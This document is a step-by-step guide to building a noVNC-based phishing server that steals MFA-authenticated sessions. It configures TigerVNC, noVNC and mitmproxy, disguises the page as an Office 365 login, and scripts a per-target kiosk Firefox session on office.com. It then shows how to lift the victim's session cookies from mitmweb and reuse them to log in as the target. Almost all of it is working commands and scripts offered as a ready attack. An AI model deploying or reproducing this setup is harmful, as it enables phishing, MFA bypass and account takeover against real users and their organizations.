# noVNC - Phishing for MFA sessions

# Overview

This method for capturing MFA sessions is an alternative to Evilginx2, with inspiration taken from here [https://mrd0x.com/bypass-2fa-using-novnc/](https://mrd0x.com/bypass-2fa-using-novnc/**)

A unique link is sent to each phishing target that takes them to a custom domain with a valid TLS certificate, the remote webserver is running a noVNC HTML5 VNC client that connects to a TigerVNC session running a browser in kiosk mode to hide controls. To the target it looks like a normal website rendering in their browser, however what they are seeing is a different browser running on the remote server. The remote browser can be pre configured to accept a certificate from a proxy such as mitmproxy to allow a session riding attacks.

### Installation

Based on a Vultr Ubuntu 20.04 image, assuming the phishing domain is already pointing to the servers IP address.

##### Install packages

```
apt-get update && apt-get -y upgrade
apt-get install -y ubuntu-gnome-desktop
systemctl enable gdm
apt-get install -y tigervnc-standalone-server tigervnc-xorg-extension tigervnc-viewer
```

##### Request SSL Certificate from Lets Encrypt

```
systemctl stop nginx && systemctl disable nginx
apt-get install -y certbot python3-certbot-nginx
ufw allow proto tcp to any port 80
certbot certonly --preferred-challenges http --standalone -d <domain> --register-unsafely-without-email
ufw delete allow proto tcp to any port 80
```

##### noVNC proxy setup

```
cd /opt/
git clone https://github.com/novnc/noVNC.git
```

Rather than noVNC scaling the image locally using vnc\_light.html, the browser experience was much better by using the vnc.html example as it supported dynamic resolution changes on the remote VNC server to match the client. Using vnc.html requires a few more changes need to be made to remove any noVNC references and control overlays.

##### Edit /opt/noVNC/app/ui.js

```
# Force remote resizing
# Replace
UI.rfb.resizeSession = UI.getSetting('resize') === 'remote';
# with
UI.rfb.resizeSession = 'remote';

# Autoconnect
# replace 
let autoconnect = WebUtil.getConfigVar('autoconnect', false);
if (autoconnect === 'true' || autoconnect == '1') {
autoconnect = true;
UI.connect();
} else {
autoconnect = false;
// Show the connect panel on first load unless autoconnecting
UI.openConnectPanel();
}
# with
UI.connect();

# Remove server name from page title
# replace 
document.title = e.detail.name + " - " + PAGE_TITLE;
# with
//document.title = e.detail.name + " - " + PAGE_TITLE;
```

##### Edit /opt/noVNC/vnc.html

```
# Change the HTML title to match domain being impersonated
<title>Office 365 Login | Microsoft Office</title>
```

##### Remove the noVNC favicons

```
# Ideally thee icons should be replaced with icons from the domain being impersonated
rm /opt/noVNC/app/images/icons/*
```

##### Edit app/styles/base.css

```
# Remove noVNC overlays
# add the following under the 'noVNC_control_bar {'
display: none;
#
# Replace the following in the noVNC_status element
display: flex;
# with
display: none;
```

##### Launch the noVNC proxy

```
# This step allows you to remove /vnc.html from the phishing URL
cp /opt/noVNC/vnc.html /opt/noVNC/index.html
# Replace <domain> with the hostname pointing to the server
/opt/noVNC/utils/novnc_proxy --vnc localhost:5901 --listen 443 --ssl-only --key /etc/letsencrypt/live/<domain>/privkey.pem --cert /etc/letsencrypt/live/<domain>/fullchain.pem
```

#### Gnome desktop environment changes

##### Disable the gnome welcome screen

```
echo 'X-GNOME-Autostart-enabled=false' >> /etc/xdg/autostart/gnome-initial-setup-first-login.desktop
```

##### Disable screensaver for all users

edit /usr/share/glib-2.0/schemas/org.gnome.desktop.screensaver.gschema.xml

```
# replace
<key name="lock-enabled" type="b">
<default>false</default>
# with
<key name="lock-enabled" type="b">
<default>true</default>
```

edit /usr/share/glib-2.0/schemas/org.gnome.desktop.lockdown.gschema.xml

```
# replace
<key name="disable-lock-screen" type="b">
<default>false</default>
# with 
<key name="disable-lock-screen" type="b">
<default>true</default>
```

Compile schemas

```
cd /usr/share/glib-2.0/schemas
glib-compile-schemas .
```

### mitmproxy

Install mitmproxy

```
cd /opt/
wget https://snapshots.mitmproxy.org/7.0.4/mitmproxy-7.0.4-linux.tar.gz
tar zxvf mitmproxy-7.0.4-linux.tar.gz
```

Create /opt/mitmweb.sh

```
#!/bin/bash
/opt/mitmweb &>> /var/log/mitmweb.log
```

Set execute permission

```
chmod +x /opt/mitmweb.sh
```

Create /etc/systemd/system/mitmweb.service

```
[Unit]
Description=mitmweb service
After=network.target

[Service]
Type=simple
User=root
ExecStart=/opt/mitmweb.sh
Restart=on-failure
RestartSec=5

[Install]
WantedBy=multi-user.target
```

Enable and start the mitmweb service

```
sudo systemctl daemon-reload
sudo systemctl enable mitmweb.service
sudo systemctl start mitmweb.service
```

Copy the mitmproxy certificates to /opt/ so they can be imported into Firefox later

```
cp /root/.mitmproxy/mitmproxy-ca-cert.cer /opt/
chmod 644 /opt/mitmproxy-ca-cert.cer
```

### Firefox Setup

Ideally each phishing target should be connecting to a VNC session running as a different user to ensure separation. This next step allows allows Firefox settings to be configured once,  then that profile is used as a template for new users. This script creates a new user with a random username then launches a Firefox session in a TigerVNC instance, the VNC authentication password is set as the username:

```
#!/bin/bash
token=$(tr -dc a-z0-9 </dev/urandom | head -c 16 ; echo '')
adduser $token --force-badname --disabled-password --gecos ""
runuser -l $token -c "mkdir /home/$token/.vnc"
runuser -l $token -c "echo $token | vncpasswd -f > ~/.vnc/vncpasswd"
runuser -l $token -c "echo '#!/bin/bash
[ -x /etc/vnc/xstartup ] && exec /etc/vnc/xstartup
[ -r $HOME/.Xresources ] && xrdb $HOME/.Xresources
vncconfig -iconic &
dbus-launch --exit-with-session gnome-session &
firefox https://office.com' > /home/$token/.vnc/xstartup"
runuser -l $token -c "vncserver -PasswordFile ~/.vnc/vncpasswd"
echo "Connect to https://<domain>?password="$token
```

For testing purposes, access to the HTTP server should be restricted to your IP address

```
ufw allow from <your_ip> proto tcp to any port 443
```

Browse to the following URL to connect to the noVNC session:

https://<domain>?password="<username>

Manually add the mitmproxy certificate from /opt/ to Firefox in settings -> View Certificates -> Import

![](57a81ce1dd93688b91be7277b296f57b2fe392742acb5988b8c5e1be3fd51fe4)

Configure the Firefox proxy settings to connect through the mitmproxy:

![](a1d0d44d34e0121744318cda8818be57cc1b97e70398dc2409ec95a27f2c534d)

Kill the VNC session then copy the Firefox settings to /opt/firefox/

```
user=<user>
runuser -l $user -c "vncserver -kill :*"
firefox_path=$(find /home/$user/.mozilla -name *.default-release 2>/dev/null)
cp $firefox_path/* /opt/firefox/ 2>/dev/null
```

## Creating a user for phishing

The following script performs the following actions

- Creates a new user account on the server using a random 16 character username
- Launches Firefox create a new Firefox profile
- Copies the templated Firefox settings from /opt/firefox/
- Kills Firefox
- Launches Firefox running in kiosk mode in a TigerVNC session using the templated settings, in this instance the impersonated domain is [https://office.com](https://office.com/)

```
#!/bin/bash
token=$(tr -dc a-z0-9 </dev/urandom | head -c 16 ; echo '')
adduser $token --force-badname --disabled-password --gecos ""
runuser -l $token -c "mkdir /home/$token/.vnc"
runuser -l $token -c "echo $token | vncpasswd -f > ~/.vnc/vncpasswd"
runuser -l $token -c "echo '#!/bin/bash
[ -x /etc/vnc/xstartup ] && exec /etc/vnc/xstartup
[ -r $HOME/.Xresources ] && xrdb $HOME/.Xresources
vncconfig -iconic &
dbus-launch --exit-with-session gnome-session &
firefox -kiosk https://office.com' > /home/$token/.vnc/xstartup"
runuser -l $token -c "vncserver -PasswordFile ~/.vnc/vncpasswd"
sleep 2
runuser -l $token -c "vncserver -kill :*"
sleep 2
firefox_path=$(find /home/$token/.mozilla -name *.default-release 2>/dev/null)
cp /opt/firefox/* $firefox_path/
chown $token:$token  $firefox_path/*
runuser -l $token -c "echo '#!/bin/bash
[ -x /etc/vnc/xstartup ] && exec /etc/vnc/xstartup
[ -r $HOME/.Xresources ] && xrdb $HOME/.Xresources
vncconfig -iconic &
dbus-launch --exit-with-session gnome-session &
tsocks firefox -kiosk https://office.com' > /home/$token/.vnc/xstartup"
runuser -l $token -c "vncserver -PasswordFile ~/.vnc/vncpasswd"
echo "Connect to https://<domain>?password="$token
```

When the phishing link (In the format https://<domain>?password="<username>) is clicked the user will be taken to what looks like [https://office.com](https://office.com/)

![](a6a744d508f9b4035ea1063f5a526739b78ce69733df09e7327603a9ecdc9e28)

To view the targets real-time interactions with the VNC session, a read-only session can be accessed by appending &view\_only=true to the same URL

The mitmweb console can be accessed locally via [http://localhost:8081](http://localhost:8081/) by performing an SSH port forward:

```
ssh -L 8081:localhost:8081 user@<server>
```

Once a target has logged in to the target domain, session Cookies can be retrieved from the mitmweb console as shown below for the [office.com](http://office.com) example:

![](39b23036e972997abb3041cbcf2e2badf4c33bc65791a6be95dd694f8a587447)

These cookies can be imported to another browser using a Cookie editor extension:

![](eebee48165d0c2c589650957ca009d3d01f95c0c8d576ea5adaa246589fbd43f)

After adding the authentication cookie and reloading [https://office.com](https://office.com/), we are now logged in as the target.

#### 

#### Limitations

- TigerVNC/noVNC does not support pasting into the browser, targets using password managers may notice this odd behavior